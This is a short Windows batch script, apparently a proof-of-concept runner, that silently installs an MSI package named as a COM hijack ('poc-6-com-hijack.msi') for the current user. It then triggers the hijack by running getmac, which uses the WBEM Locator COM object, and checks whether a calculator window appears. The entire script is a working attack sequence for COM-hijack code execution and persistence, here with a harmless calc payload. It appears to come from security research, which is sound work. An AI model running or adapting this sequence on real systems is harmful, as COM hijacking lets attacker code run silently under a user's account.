@echo off
echo [*] Installing COM Hijack MSI...
msiexec /i "%~dp0build\poc-6-com-hijack.msi" ALLUSERS="" /q

echo.
echo [*] COM Hijack is now in place.
echo [*] Triggering via getmac (uses WBEM Locator COM object)...
echo.
timeout /t 3 /nobreak >nul
getmac
echo.
echo [*] If calc appeared, the COM hijack worked!
